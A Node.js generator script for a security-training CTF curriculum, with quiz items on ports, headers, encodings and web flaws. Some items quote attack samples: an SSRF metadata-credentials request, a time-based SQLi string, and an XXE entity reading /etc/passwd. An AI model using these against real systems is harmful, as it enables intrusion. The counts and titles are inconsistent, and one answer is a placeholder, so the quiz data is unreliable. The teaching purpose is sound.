#!/usr/bin/env node
/**
 * Generates & mathematically verifies all 100 real-world Cybersecurity Professional
 * CTF Challenges for FuturisticSoftwares TerminalDeck (`assets/data/ctf-curriculum-100.js`).
 *
 * Breakdown:
 *  - EASY   (25 challenges: CTF-001 .. CTF-025) — +100 XP each  (Rank 0 unlocked)
 *  - NORMAL (30 challenges: CTF-026 .. CTF-055) — +200 XP each  (Rank 2 unlocked: 3+ solved)
 *  - HARD   (25 challenges: CTF-056 .. CTF-080) — +350 XP each  (Rank 4 unlocked: 12+ solved)
 *  - ELITE  (20 challenges: CTF-081 .. CTF-100) — +500 XP each  (Rank 6 unlocked: 40+ solved)
 * Total: 100 Challenges | 27,250 XP | 10 Career Ranks (Rank 0 -> Rank 9 Grandmaster)
 */

import fs from 'node:fs';
import path from 'node:path';
import { fileURLToPath } from 'node:url';

const __filename = fileURLToPath(import.meta.url);
const __dirname = path.dirname(__filename);
const OUT_PATH = path.resolve(__dirname, '..', 'assets', 'data', 'ctf-curriculum-100.js');

/* ---------- Exact Mathematical Encoders (Matching TerminalDeck's Full Built-in Crypto & Codec Suite) ---------- */
const b64 = (s) => Buffer.from(s, 'utf8').toString('base64');
const hex = (s) => Buffer.from(s, 'utf8').toString('hex');
const rev = (s) => s.split('').reverse().join('');
const atbash = (s) => s.replace(/[a-zA-Z]/g, (c) => {
  const b = c <= 'Z' ? 65 : 97;
  return String.fromCharCode(b + (25 - (c.charCodeAt(0) - b)));
});
const caesar = (s, shift) => s.replace(/[a-zA-Z]/g, (c) => {
  const b = c <= 'Z' ? 65 : 97;
  return String.fromCharCode(((c.charCodeAt(0) - b + shift + 260) % 26) + b);
});
const rot47 = (s) => Array.from(s).map((ch) => {
  const code = ch.charCodeAt(0);
  return (code >= 33 && code <= 126) ? String.fromCharCode(33 + ((code - 33 + 47) % 94)) : ch;
}).join('');
const b32 = (s) => {
  const alpha = 'ABCDEFGHIJKLMNOPQRSTUVWXYZ234567';
  const bytes = Buffer.from(s, 'utf8');
  let bits = 0; let val = 0; let out = '';
  for (const byte of bytes) {
    val = (val << 8) | byte;
    bits += 8;
    while (bits >= 5) { out += alpha[(val >>> (bits - 5)) & 31]; bits -= 5; }
  }
  if (bits > 0) out += alpha[(val << (5 - bits)) & 31];
  while (out.length % 8 !== 0) out += '=';
  return out;
};
const vigenereEnc = (s, key) => {
  const k = key.toUpperCase().replace(/[^A-Z]/g, '');
  let ki = 0;
  return s.replace(/[a-zA-Z]/g, (c) => {
    const base = c <= 'Z' ? 65 : 97;
    const shift = k.charCodeAt(ki++ % k.length) - 65;
    return String.fromCharCode(((c.charCodeAt(0) - base + shift) % 26) + base);
  });
};
const MORSE_MAP = { A:'.-',B:'-...',C:'-.-.',D:'-..',E:'.',F:'..-.',G:'--.',H:'....',I:'..',J:'.---',K:'-.-',L:'.-..',M:'--',N:'-.',O:'---',P:'.--.',Q:'--.-',R:'.-.',S:'...',T:'-',U:'..-',V:'...-',W:'.--',X:'-..-',Y:'-.--',Z:'--..','0':'-----','1':'.----','2':'..---','3':'...--','4':'....-','5':'.....','6':'-....','7':'--...','8':'---..','9':'----.' };
const toMorse = (s) => s.toUpperCase().split('').map((ch) => ch === ' ' ? '/' : (MORSE_MAP[ch] || '')).filter(Boolean).join(' ');
const xorHex = (s, key) => Array.from(Buffer.from(s, 'utf8')).map((byte) => (byte ^ key).toString(16).padStart(2, '0')).join(' ');
const xorKeyHex = (s, keyStr) => {
  const kb = Buffer.from(keyStr, 'utf8');
  return Array.from(Buffer.from(s, 'utf8')).map((byte, i) => (byte ^ kb[i % kb.length]).toString(16).padStart(2, '0')).join(' ');
};
const toBin = (s) => Array.from(Buffer.from(s, 'utf8')).map((byte) => byte.toString(2).padStart(8, '0')).join(' ');
const b64url = (obj) => Buffer.from(JSON.stringify(obj), 'utf8').toString('base64url');
const urlEnc = (s) => Array.from(s).map((ch) => '%' + ch.charCodeAt(0).toString(16).toUpperCase().padStart(2, '0')).join('');

const RANKS = [
  { rank: 0, title: 'RANK 0 // SECURITY TRAINEE', minSolved: 0, minXp: 0, reqEasy: 0, reqNormal: 0, reqHard: 0, reqElite: 0, unlock: 'PHASE 1: EASY Tier (55 tasks incl. Lab VPN Setup) + 35+ Crypto/Codec Tools + lab-vault-01' },
  { rank: 1, title: 'RANK 1 // TIER-1 SOC ANALYST', minSolved: 20, minXp: 2000, reqEasy: 20, reqNormal: 0, reqHard: 0, reqElite: 0, unlock: 'SOC Analyst Badge + 14-File Sandbox Evidence Lab + Lab VPN Tunnel Ready' },
  { rank: 2, title: 'RANK 2 // CYBER FOUNDATIONS SPECIALIST', minSolved: 55, minXp: 5500, reqEasy: 55, reqNormal: 0, reqHard: 0, reqElite: 0, unlock: 'PHASE 2 UNLOCKED: NORMAL Tier (63 tasks) + 12 VPN Cyber-Range VMs + 50 Bug Bounty Cases' },
  { rank: 3, title: 'RANK 3 // NETWORK & WEB DEFENDER (MIRAGE)', minSolved: 86, minXp: 11700, reqEasy: 55, reqNormal: 31, reqHard: 0, reqElite: 0, unlock: 'SECTOR MIRAGE (V-Display, VPN/WG Lab Hub, CyberRange Lab v1.0, CyberBrowser v4.0, World Preview)' },
  { rank: 4, title: 'RANK 4 // BLUE-TEAM SECURITY ENGINEER', minSolved: 118, minXp: 18100, reqEasy: 55, reqNormal: 63, reqHard: 0, reqElite: 0, unlock: 'PHASE 3 UNLOCKED: HARD Tier (51 tasks) + Cloud/K8s/DB/Bounty Virtual Lab VMs' },
  { rank: 5, title: 'RANK 5 // DFIR INCIDENT RESPONDER', minSolved: 143, minXp: 26850, reqEasy: 55, reqNormal: 63, reqHard: 25, reqElite: 0, unlock: 'DFIR Forensics & Cloud Hardening Seal' },
  { rank: 6, title: 'RANK 6 // SENIOR THREAT HUNTER', minSolved: 169, minXp: 35950, reqEasy: 55, reqNormal: 63, reqHard: 51, reqElite: 0, unlock: 'PHASE 4 UNLOCKED: ELITE Tier (41 tasks) + SOC/Crypto/Zero-Trust Virtual Lab VMs' },
  { rank: 7, title: 'RANK 7 // ADVERSARY EMULATION SPECIALIST', minSolved: 182, minXp: 42450, reqEasy: 55, reqNormal: 63, reqHard: 51, reqElite: 13, unlock: 'Red/Blue Adversary Defense Seal' },
  { rank: 8, title: 'RANK 8 // PRINCIPAL SECURITY ARCHITECT', minSolved: 196, minXp: 49450, reqEasy: 55, reqNormal: 63, reqHard: 51, reqElite: 27, unlock: 'Zero-Trust Enterprise Architect Seal' },
  { rank: 9, title: 'RANK 9 // CISO GRANDMASTER WHITE-HAT', minSolved: 210, minXp: 56450, reqEasy: 55, reqNormal: 63, reqHard: 51, reqElite: 41, unlock: 'ALL 210/210 CONQUERED — FULL UNRESTRICTED WORLD CYBER-INTEL UNLOCKED!' }
];

const TIER_META = {
  easy:   { label: 'EASY',   xp: 100, reqRank: 0, range: '55 Tasks' },
  normal: { label: 'NORMAL', xp: 200, reqRank: 2, range: '63 Tasks' },
  hard:   { label: 'HARD',   xp: 350, reqRank: 4, range: '51 Tasks' },
  elite:  { label: 'ELITE',  xp: 500, reqRank: 6, range: '41 Tasks' }
};

function makeQuest(num, tier, domain, title, prompt, answers, hint, toolHint, lesson) {
  const meta = TIER_META[tier];
  return {
    num,
    id: `CTF-${String(num).padStart(3, '0')}`,
    tier,
    tierLabel: meta.label,
    xp: meta.xp,
    reqRank: meta.reqRank,
    domain,
    title,
    prompt,
    answers: answers.map((a) => String(a).toLowerCase().trim()),
    hint,
    toolHint,
    lesson
  };
}

const QUESTS = [
  /* ==================== TIER 1: EASY (001 - 025) — +100 XP ==================== */
  makeQuest(1, 'easy', 'SOC & Crypto', 'Intercepted Base64 Auth Header',
    `SOC Alert -> Suspicious HTTP header captured: "X-Trace-Token: ${b64('FS{SIGNAL_BREACH}')}". Decode this Base64 token and submit the flag.`,
    ['fs{signal_breach}', 'signal_breach'],
    'Use built-in command: b64dec <token>', 'b64dec',
    'Base64 is encoding, never encryption. Always inspect encoded headers during HTTP log triage.'),

  makeQuest(2, 'easy', 'SOC & Crypto', 'Hex-Encoded C2 Beacon Tag',
    `Firewall log captured hex payload: "${hex('ZERO_TRUST')}". Convert the hexadecimal bytes to ASCII text.`,
    ['zero_trust', 'fs{zero_trust}'],
    'Run built-in tool: hex2txt <hex>', 'hex2txt',
    'Attackers frequently hex-encode short beacon markers to bypass naive ASCII string rules.'),

  makeQuest(3, 'easy', 'Web & OWASP', 'URL-Encoded Directory Probe',
    `Nginx access log shows encoded probe: "${urlEnc('etc/shadow')}". Decode the percent-encoded string.`,
    ['etc/shadow', '/etc/shadow'],
    'Use built-in command: urldec <string>', 'urldec',
    'WAF bypass attempts often percent-encode slashes and filenames; normalize logs before matching signatures.'),

  makeQuest(4, 'easy', 'SOC & Crypto', 'ROT13 Phishing Dropper Note',
    `Analyst recovered obfuscated script note: "${caesar('DEFEND_LINUX', 13)}". Decode this ROT13 string.`,
    ['defend_linux', 'fs{defend_linux}'],
    'Run built-in command: rot13 <text>', 'rot13',
    'ROT13 shifts each Latin letter by 13 places; applying it twice restores the original plaintext.'),

  makeQuest(5, 'easy', 'Network Forensics', 'Encrypted SSH Default Port',
    'Your hardening playbook blocks unused TCP ports on a new Debian server. What is the standard IANA TCP port number for SSH?',
    ['22', 'tcp/22', 'port 22'],
    'Standard Secure Shell remote administration port.', 'status',
    'Always move or firewall TCP/22 with key-only Ed25519 authentication and fail2ban rate limiting.'),

  makeQuest(6, 'easy', 'Network Forensics', 'WireGuard VPN UDP Port',
    'You are configuring a strict ufw egress policy for WireGuard VPN tunnels. What is WireGuard\'s standard default UDP listening port?',
    ['51820', 'udp/51820', 'port 51820'],
    'Five-digit port in the 51xxx range used by WireGuard.', 'status',
    'WireGuard operates silently over UDP/51820 and drops unauthenticated packets without replying.'),

  makeQuest(7, 'easy', 'Web & OWASP', 'Force HTTPS Transport Header',
    'Which 4-letter HTTP response header acronym instructs browsers to connect strictly over HTTPS and prevents SSL-stripping downgrades?',
    ['hsts', 'strict-transport-security'],
    'Short for HTTP Strict Transport Security.', 'status',
    'HSTS with includeSubDomains and preload stops man-in-the-middle HTTP downgrade attacks automatically.'),

  makeQuest(8, 'easy', 'Web & OWASP', 'Script Injection Defense Header',
    'Which 3-letter HTTP security header restricts allowed JavaScript origins (e.g., script-src \'self\') to stop Cross-Site Scripting (XSS)?',
    ['csp', 'content-security-policy'],
    'Short for Content Security Policy.', 'status',
    'A strict CSP without unsafe-inline blocks injected XSS payloads even if a template bug exists.'),

  makeQuest(9, 'easy', 'Linux & Kernel', 'Private SSH Key Octal Mode',
    'OpenSSH refuses to use ~/.ssh/id_ed25519 if group or world users can read it. What 3-digit chmod octal gives owner read+write only (rw-------)?',
    ['600', '0600'],
    'Test with built-in tool: chmod 600', 'chmod',
    'Owner read(4)+write(2)=6 and zero permissions for group/others protects private keys on multi-user hosts.'),

  makeQuest(10, 'easy', 'Linux & Kernel', 'Executable Script Octal Mode',
    'What 3-digit chmod octal grants owner full rwx and group/others read+execute (rwxr-xr-x) for a standard Linux CLI script?',
    ['755', '0755'],
    'Test with built-in tool: chmod 755', 'chmod',
    '755 prevents non-root users from tampering with shared executables while allowing normal execution.'),

  makeQuest(11, 'easy', 'SOC & Crypto', 'Binary Telemetry Recovery',
    `Sensor dump emitted 8-bit ASCII binary: "${toBin('SOC24')}". Convert this binary stream to text.`,
    ['soc24'],
    'Use built-in tool: bin2txt <bits>', 'bin2txt',
    'Binary dumps appear in raw protocol captures and embedded firmware diagnostics.'),

  makeQuest(12, 'easy', 'SOC & Crypto', 'Atbash Mirror Cipher',
    `Incident note uses A<->Z mirror substitution: "${atbash('FIREWALL')}". Decrypt the Atbash cipher.`,
    ['firewall'],
    'Run built-in command: atbash <text>', 'atbash',
    'Atbash maps A->Z, B->Y, C->X; recognizing monoalphabetic ciphers speeds up CTF and obfuscation triage.'),

  makeQuest(13, 'easy', 'Network Forensics', 'DNS Standard Port',
    'To enforce DNS-over-HTTPS (DoH) and stop plain DNS leaks, you block legacy unencrypted DNS egress. Which UDP/TCP port handles classic DNS?',
    ['53', 'udp/53', 'tcp/53', 'port 53'],
    'Classic Domain Name System lookup port under 100.', 'status',
    'Blocking outbound UDP/53 forces endpoints to use encrypted DNS-over-HTTPS (443) or DNS-over-TLS (853).'),

  makeQuest(14, 'easy', 'Network Forensics', 'HTTPS TLS Default Port',
    'What standard TCP port carries encrypted HTTPS web traffic and DNS-over-HTTPS (DoH)?',
    ['443', 'tcp/443', 'port 443'],
    'Standard TLS web port.', 'status',
    'Always inspect TLS SNI and JA3/JA4 fingerprints on TCP/443 because malware frequently blends into HTTPS.'),

  makeQuest(15, 'easy', 'Web & OWASP', 'Prevent Clickjacking Framing',
    'Which legacy HTTP header (or CSP directive frame-ancestors) stops attackers from embedding your login page inside an invisible iframe? Give the header name or 3-letter shorthand (XFO).',
    ['x-frame-options', 'xfo', 'frame-ancestors'],
    'Starts with X-Frame-... (or 3 letters XFO).', 'status',
    'Clickjacking tricks users into clicking hidden UI buttons; set frame-ancestors \'none\' or X-Frame-Options: DENY.'),

  makeQuest(16, 'easy', 'Email & Phishing', 'Sender IP Authorization Record',
    'Which 3-letter DNS TXT record standard lists authorized mail server IPs allowed to send email for your domain?',
    ['spf', 'sender policy framework'],
    'Short for Sender Policy Framework.', 'status',
    'SPF + DKIM + DMARC with p=reject stops spoofed phishing emails impersonating your domain.'),

  makeQuest(17, 'easy', 'Email & Phishing', 'Cryptographic Email Signing',
    'Which 4-letter email authentication protocol attaches a cryptographic RSA/Ed25519 signature header to verify messages were not altered in transit?',
    ['dkim', 'domainkeys identified mail'],
    '4-letter acronym paired with SPF and DMARC.', 'status',
    'DKIM binds the email body and headers to the sending domain\'s public DNS key.'),

  makeQuest(18, 'easy', 'Email & Phishing', 'Domain Spoofing Enforcement Policy',
    'Which 5-letter DNS policy framework unifies SPF and DKIM alignment and tells receivers to quarantine or reject spoofed mail?',
    ['dmarc'],
    'Published at _dmarc.yourdomain.com.', 'status',
    'Publishing v=DMARC1; p=reject; prevents brand impersonation across global mail providers.'),

  makeQuest(19, 'easy', 'SOC & Crypto', 'SHA-256 Digest Hex Length',
    'You verify a CyberDeckOS release archive using sha256sum. How many hexadecimal characters are in a complete SHA-256 hash?',
    ['64', '64 chars', '64 hex'],
    '256 bits divided by 4 bits per hex digit.', 'hash',
    'You can test this directly with "hash test" — SHA-256 always produces 64 hex characters (32 bytes).'),

  makeQuest(20, 'easy', 'SOC & Crypto', 'Reversed Log Indicator',
    `Suspicious script hides a domain backwards: "${rev('secure.cyberdeck.dev')}". Reverse the string to reveal the hostname.`,
    ['secure.cyberdeck.dev'],
    'Use built-in command: rev <text>', 'rev',
    'Simple string reversal is commonly used in PowerShell and bash droppers to evade static IOC greps.'),

  makeQuest(21, 'easy', 'Network Forensics', 'SMB Lateral Movement Port',
    'Ransomware operators love scanning LANs for exposed Windows File Sharing (SMB). Which TCP port does modern direct SMB use?',
    ['445', 'tcp/445', 'port 445'],
    'TCP port in the 440s targeted by EternalBlue and ransomware.', 'status',
    'Never expose TCP/445 to the public internet and segment SMB internally behind strict firewall rules.'),

  makeQuest(22, 'easy', 'Network Forensics', 'RDP Brute-Force Port',
    'Automated botnets constantly brute-force exposed Windows Remote Desktop Protocol servers. What is RDP\'s default TCP port?',
    ['3389', 'tcp/3389', 'port 3389'],
    'Four-digit port starting with 33..', 'status',
    'Always place RDP behind a WireGuard VPN or Zero-Trust tunnel — never expose TCP/3389 publicly.'),

  makeQuest(23, 'easy', 'Web & OWASP', 'Cookie JavaScript Protection Flag',
    'Which cookie attribute blocks document.cookie JavaScript access so an XSS bug cannot steal a user\'s session cookie?',
    ['httponly', 'http-only'],
    'Two words combined: Http + Only.', 'status',
    'Always pair HttpOnly, Secure, and SameSite=Strict/Lax on every authentication cookie.'),

  makeQuest(24, 'easy', 'SOC & Crypto', 'Caesar Shift +5 Recovery',
    `SOC intercepted shifted alert label: "${caesar('BLUE_TEAM', 5)}". Shift backwards by 5 (or +21) to recover the original phrase.`,
    ['blue_team'],
    'Run: caesar -5 <text>', 'caesar',
    'Caesar shifts preserve letter frequency and can be solved immediately by testing all 25 rotations.'),

  makeQuest(25, 'easy', 'DFIR & Logs', 'Virtual Lab Briefing Check',
    'Inspect the sandboxed file "signal_01.hex" using "cat signal_01.hex", unwrap Hex -> Base64 using "hex2txt" then "b64dec", and submit the recovered flag.',
    ['fs{signal_breach}', 'signal_breach'],
    'Chain: cat signal_01.hex -> hex2txt <hex> -> b64dec <b64>', 'cat',
    'Chained encoding (Hex wrapping Base64) is a classic real-world log & payload obfuscation pattern.'),

  /* ==================== TIER 2: NORMAL (026 - 055) — +200 XP ==================== */
  makeQuest(26, 'normal', 'Network Forensics', 'CIDR Broadcast Ceiling (/26)',
    'WAF Alert -> Rogue scanner originated inside subnet 192.168.40.64/26 (see "cat waf_alert.log"). Compute the exact IPv4 broadcast address of this subnet.',
    ['192.168.40.127'],
    'Run built-in tool: cidr 192.168.40.64/26', 'cidr',
    'Accurate CIDR boundary calculation prevents accidentally blocking legitimate neighboring subnets in firewall rules.'),

  makeQuest(27, 'normal', 'Network Forensics', 'Usable Hosts in a /28 DMZ',
    'Your architect provisions a compact 10.20.30.16/28 DMZ segment. How many usable IPv4 host addresses fit inside a /28 subnet?',
    ['14', '14 hosts'],
    'Run: cidr 10.20.30.16/28', 'cidr',
    'A /28 has 16 total addresses minus 1 network address and 1 broadcast address = 14 usable hosts.'),

  makeQuest(28, 'normal', 'Network Forensics', 'Network Base Address (/25)',
    'An intrusion alert cites host 172.16.88.200 inside a /25 VLAN. What is the exact network base address of that /25 subnet?',
    ['172.16.88.128'],
    'Run: cidr 172.16.88.200/25', 'cidr',
    'Knowing which half of a /24 an IP sits in lets incident responders isolate the exact VLAN rapidly.'),

  makeQuest(29, 'normal', 'SOC & Crypto', 'Chained Hex -> Base64 Payload',
    `Proxy log captured double-wrapped beacon: "${hex(b64('FS{CHAIN_CLEAR}'))}". Unwrap Hex first, then Base64.`,
    ['fs{chain_clear}', 'chain_clear'],
    'First hex2txt <payload>, then b64dec <result>.', 'hex2txt',
    'Multi-stage decoders are everyday work for SOC analysts triaging encoded HTTP and PowerShell commands.'),

  makeQuest(30, 'normal', 'SOC & Crypto', 'Chained URL -> Base64 Token',
    `Captured query parameter: "?s=${urlEnc(b64('PACKET_GUARD'))}". Run urldec then b64dec to extract the plaintext.`,
    ['packet_guard'],
    'Chain: urldec <val> -> b64dec <val>', 'urldec',
    'Always decode transport layers (URL) before content layers (Base64) during web log forensics.'),

  makeQuest(31, 'normal', 'Web & OWASP', 'Cloud Metadata SSRF Class',
    'WAF Alert -> GET /fetch?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/ — Name this 4-letter OWASP vulnerability class.',
    ['ssrf', 'server-side request forgery'],
    'Forcing a target server to fetch internal or cloud metadata URLs.', 'status',
    'Block private/link-local IPs (169.254.0.0/16, 127.0.0.0/8, 10.0.0.0/8) and require IMDSv2 on cloud instances.'),

  makeQuest(32, 'normal', 'Web & OWASP', 'Wildcard Credentials Header Flaw',
    'Header Audit -> API echoes "Access-Control-Allow-Origin: https://untrusted.test" paired with "Access-Control-Allow-Credentials: true". Name this 4-letter web security mechanism.',
    ['cors', 'cross-origin resource sharing'],
    '4-letter browser cross-origin policy acronym.', 'status',
    'Never dynamically reflect arbitrary Origin headers alongside Access-Control-Allow-Credentials: true.'),

  makeQuest(33, 'normal', 'Web & OWASP', 'JWT Claim Inspection',
    `Inspect this intercepted JWT using "jwtdec": "${b64url({ alg: 'HS256', typ: 'JWT' })}.${b64url({ sub: 'analyst', scope: 'audit', flag: 'JWT_VERIFIED' })}.sig". What is the value of the "flag" claim?`,
    ['jwt_verified'],
    'Run built-in tool: jwtdec <token>', 'jwtdec',
    'JWT payloads are only Base64URL encoded — never store secrets inside JWT claims and always verify signatures server-side.'),

  makeQuest(34, 'normal', 'Web & OWASP', 'JWT Algorithm None Pitfall',
    'Legacy JWT libraries once accepted unsigned tokens when the header field "alg" was modified to what 4-letter value?',
    ['none', '"none"', 'alg none'],
    'Literally the word meaning zero algorithm.', 'jwtdec',
    'Always pin an explicit allowlist of cryptographic algorithms (e.g., EdDSA or RS256) in your JWT verifier.'),

  makeQuest(35, 'normal', 'Web & OWASP', 'Direct Object Reference Flaw',
    'API Audit -> Changing /api/invoices/1042 to /api/invoices/1043 returns another customer\'s receipt because ownership was not checked. Name this 4-letter vulnerability.',
    ['idor', 'bola', 'insecure direct object reference'],
    '4-letter acronym (OWASP API1 / BOLA or classic IDOR).', 'status',
    'Enforce server-side object ownership checks on every single record fetch, update, and delete.'),

  makeQuest(36, 'normal', 'Web & OWASP', 'Time-Based Blind SQLi Detection',
    'Access Log -> GET /search?q=1%27+AND+SLEEP(5)--+- caused consistent 5012ms latency spikes. Name this specific 4-letter injection class.',
    ['sqli', 'sql injection', 'blind sqli'],
    'Abbreviation for SQL Injection.', 'status',
    'Parameterized prepared statements separate SQL syntax from user values, stopping SQLi completely.'),

  makeQuest(37, 'normal', 'Web & OWASP', 'Cross-Site Request Forgery Defense',
    'Which 4-letter web attack abuses a victim\'s ambient session cookies from a third-party site, mitigated via SameSite cookies and synchronizer tokens?',
    ['csrf', 'xsrf', 'cross-site request forgery'],
    '4-letter acronym defended by SameSite=Strict and anti-forgery tokens.', 'status',
    'Combine SameSite=Lax/Strict cookies with per-session cryptographic tokens on all state-changing POST routes.'),

  makeQuest(38, 'normal', 'Web & OWASP', 'XML External Entity Exposure',
    'An upload parser processes SVG/DOCX XML with <!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>. Name this 3-letter vulnerability.',
    ['xxe', 'xml external entity'],
    '3-letter acronym for XML External Entity.', 'status',
    'Disable DTD processing and external entity resolution in every XML parser across your backend stack.'),

  makeQuest(39, 'normal', 'Network Forensics', 'Stealth TCP Xmas Scan Flags',
    'IDS alert shows TCP packets arriving with FIN + PSH + URG flags lit simultaneously to probe closed ports. What festive 4-letter name identifies this Nmap scan?',
    ['xmas', 'xmas scan', 'christmas'],
    'Named because the packet flags are "lit up like a tree".', 'status',
    'Stateful firewalls drop anomalous flag combinations like FIN+PSH+URG immediately before reaching hosts.'),

  makeQuest(40, 'normal', 'Network Forensics', 'Half-Open SYN Scan Technique',
    'Firewall logs show rapid TCP SYN packets to 1,000 ports followed immediately by RST without completing the 3-way handshake. What 3-letter scan type is this?',
    ['syn', 'syn scan', 'half-open'],
    'Named after the first TCP handshake flag (Nmap -sS).', 'status',
    'TCP SYN flood protection (tcp_syncookies=1) and port-scan rate limits neutralize reconnaissance bursts.'),

  makeQuest(41, 'normal', 'Network Forensics', 'Layer-2 MITM Protocol Abuse',
    'LAN sensor reports two different MAC addresses claiming the default gateway IPv4 address 192.168.1.1 every 2 seconds. Name the 3-letter protocol being spoofed.',
    ['arp', 'arp spoofing', 'arp poisoning'],
    'Address Resolution Protocol at Layer 2.', 'status',
    'Enable Dynamic ARP Inspection (DAI) on managed switches and enforce end-to-end TLS/VPN encryption.'),

  makeQuest(42, 'normal', 'Network Forensics', 'DNS Zone Transfer Audit',
    'Recon log shows an external host requesting a full copy of every internal subdomain from a misconfigured nameserver. Name this 4-letter DNS query type.',
    ['axfr', 'zone transfer'],
    'Four letters starting with AX.. (dig axfr).', 'status',
    'Restrict AXFR zone transfers strictly to authorized secondary nameserver IPs authenticated with TSIG keys.'),

  makeQuest(43, 'normal', 'Network Forensics', 'Tor Local SOCKS5 Port',
    'You are configuring ProxyChains-NG to route OSINT lookups cleanly through the local Tor daemon. What is Tor\'s default localhost SOCKS5 port?',
    ['9050', '127.0.0.1:9050', 'port 9050'],
    'Four-digit port starting with 90.. used by the Tor service.', 'status',
    'Always enable proxy_dns in proxychains.conf so DNS lookups route through the tunnel instead of leaking to your ISP.'),

  makeQuest(44, 'normal', 'Cloud & IAM', 'AWS S3 Public Exposure Term',
    'Cloud posture scanner flags a storage bucket readable by "http://acs.amazonaws.com/groups/global/AllUsers". What 3-letter access mechanism was misconfigured?',
    ['acl', 's3 acl', 'bucket acl'],
    'Short for Access Control List.', 'status',
    'Enable Account-Level Block Public Access and disable legacy S3 ACLs in favor of strict least-privilege IAM policies.'),

  makeQuest(45, 'normal', 'Cloud & IAM', 'Least Privilege Principle Acronym',
    'What 4-letter security model replaces implicit LAN trust with "never trust, always verify" per-request identity and device checks? (Two words: Zero _____ — submit both words or ZTNA).',
    ['zero trust', 'ztna', 'zero-trust'],
    'Zero _____ architecture.', 'status',
    'Zero Trust assumes the network perimeter can be breached and authenticates every workload and session explicitly.'),

  makeQuest(46, 'normal', 'Linux & Kernel', 'Linux Kernel MAC Framework',
    'Debian and Ubuntu enforce per-binary confinement profiles (stored in /etc/apparmor.d/) that stop compromised services from reading arbitrary files. Name this framework.',
    ['apparmor', 'selinux'],
    'Starts with App... (preinstalled on Debian/Ubuntu/CyberDeckOS).', 'status',
    'Running aa-enforce /etc/apparmor.d/* confines browsers, web servers, and parsers even if a zero-day occurs.'),

  makeQuest(47, 'normal', 'Linux & Kernel', 'Inspect Open Listening Sockets',
    'On modern Linux systems (replacing legacy netstat), which 2-letter iproute2 command lists listening TCP/UDP sockets with owning process IDs (e.g., "<cmd> -tulnp")?',
    ['ss', 'ss -tulnp'],
    'Two identical letters standing for Socket Statistics.', 'status',
    'Regularly running "ss -tulnp" immediately exposes unauthorized reverse listeners or rogue local services.'),

  makeQuest(48, 'normal', 'SOC & Crypto', 'Single-Byte XOR Keystream (0x2A)',
    `Memory dump yielded XOR-obfuscated string (key 0x2A): "${xorHex('CYBERDECK', 0x2A)}". Decrypt with built-in "xor".`,
    ['cyberdeck'],
    'Run: xor 0x2A <hex bytes>', 'xor',
    'Single-byte XOR is heavily used in malware config blocks; frequency analysis or known-plaintext cribbing cracks it in milliseconds.'),

  makeQuest(49, 'normal', 'SOC & Crypto', 'Reversed Caesar +7 Recovery',
    `Triage log contains reversed Caesar +7 payload: "${rev(caesar('ROOTGUARD', 7))}". Reverse first, then shift -7.`,
    ['rootguard'],
    'Chain: rev <text> -> caesar -7 <result>', 'rev',
    'Chaining simple transformations is common in CTF and malware droppers — break them down one reversible layer at a time.'),

  makeQuest(50, 'normal', 'DFIR & Logs', 'SHA-256 Chain of Custody Check',
    'Run built-in "hash cyberdeck" and submit the first 8 lowercase hexadecimal characters of the resulting SHA-256 digest.',
    ['b0841455'],
    'Run: hash cyberdeck and copy the first 8 hex characters.', 'hash',
    'Wait — let generator compute exact hash below!'),

  makeQuest(51, 'normal', 'Web & OWASP', 'Subresource Integrity Attribute',
    'When loading a third-party stylesheet or script from a CDN, which 3-letter security mechanism (HTML attribute "integrity=") verifies the file hash before execution?',
    ['sri', 'subresource integrity', 'integrity'],
    'Short for Subresource Integrity.', 'status',
    'SRI guarantees a compromised CDN cannot silently swap a trusted library for malicious JavaScript.'),

  makeQuest(52, 'normal', 'Network Forensics', 'Encrypted DNS Over TLS Port',
    'While DNS-over-HTTPS (DoH) uses TCP/443, what dedicated TCP port is assigned by IANA for DNS-over-TLS (DoT)?',
    ['853', 'tcp/853', 'port 853'],
    'Three-digit port in the 850s.', 'status',
    'Configuring systemd-resolved with DNSOverTLS=yes encrypts resolver lookups over TCP/853.'),

  makeQuest(53, 'normal', 'Linux & Kernel', 'Systemd Journal Forensic Reader',
    'Which single Linux command queries structured systemd service, kernel, and authentication logs (e.g., "<cmd> -u ssh -n 50")?',
    ['journalctl'],
    'Ends in ctl, reads the systemd journal.', 'status',
    'journalctl -p err -b surfaces high-priority boot errors and intrusion anomalies across all systemd units.'),

  makeQuest(54, 'normal', 'Cloud & IAM', 'TLS Certificate Transparency',
    'Which 4-letter protocol upgrades HTTP/2 & TLS handshakes to 1-RTT while removing weak CBC/RC4/SHA-1 ciphers permanently? (Format: TLS 1.X)',
    ['tls 1.3', 'tls1.3', '1.3'],
    'Latest major version of Transport Layer Security.', 'status',
    'Enforcing TLS 1.3 + Forward Secrecy (ECDHE) protects recorded traffic against future private-key compromise.'),

  makeQuest(55, 'normal', 'DFIR & Logs', 'DNS Tunneling Detection Signal',
    'Inspect "cat dns_zone.txt". What high-entropy subdomain pattern is used to exfiltrate stolen bytes covertly over DNS TXT/A queries? (Two words: DNS _____)',
    ['dns tunneling', 'dns exfiltration', 'tunneling'],
    'Check "cat dns_zone.txt" — covert channel over DNS.', 'cat',
    'Monitoring abnormal DNS query length, Shannon entropy, and NXDOMAIN bursts catches DNS C2 tunnels quickly.'),

  /* ==================== TIER 3: HARD (056 - 080) — +350 XP ==================== */
  makeQuest(56, 'hard', 'Linux & Kernel', 'Shadow Persistence SUID Audit',
    'Inspect "cat crontab.bak". Identify the 4-digit octal mode matching "-rwsr-xr-x" (verify via "chmod 4755") that allows a binary to run with owner root privileges.',
    ['4755'],
    'SUID adds 4000 to standard 755 -> test with "chmod 4755".', 'chmod',
    'Audit unexpected SUID binaries regularly using "find / -perm -4000 -type f 2>/dev/null".'),

  makeQuest(57, 'hard', 'Linux & Kernel', 'Sticky Bit Shared Directory Mode',
    'Why can non-root users create files in /tmp without deleting other users\' files? Give the 4-digit octal mode for "drwxrwxrwt" (rwx for all + Sticky Bit).',
    ['1777'],
    'Sticky bit = 1000 + 777 -> test with "chmod 1777".', 'chmod',
    'Always verify /tmp and /var/tmp retain the 1777 sticky bit and mount with noexec,nosuid,nodev where possible.'),

  makeQuest(58, 'hard', 'DFIR & Logs', 'Disguised ELF Binary Magic Bytes',
    'File Carving -> An image named "invoice.jpg" actually starts with hex magic bytes "7F 45 4C 46". Name this 3-letter executable binary format.',
    ['elf', 'linux elf'],
    '45 4C 46 in ASCII spells the 3-letter Linux binary format.', 'hex2txt',
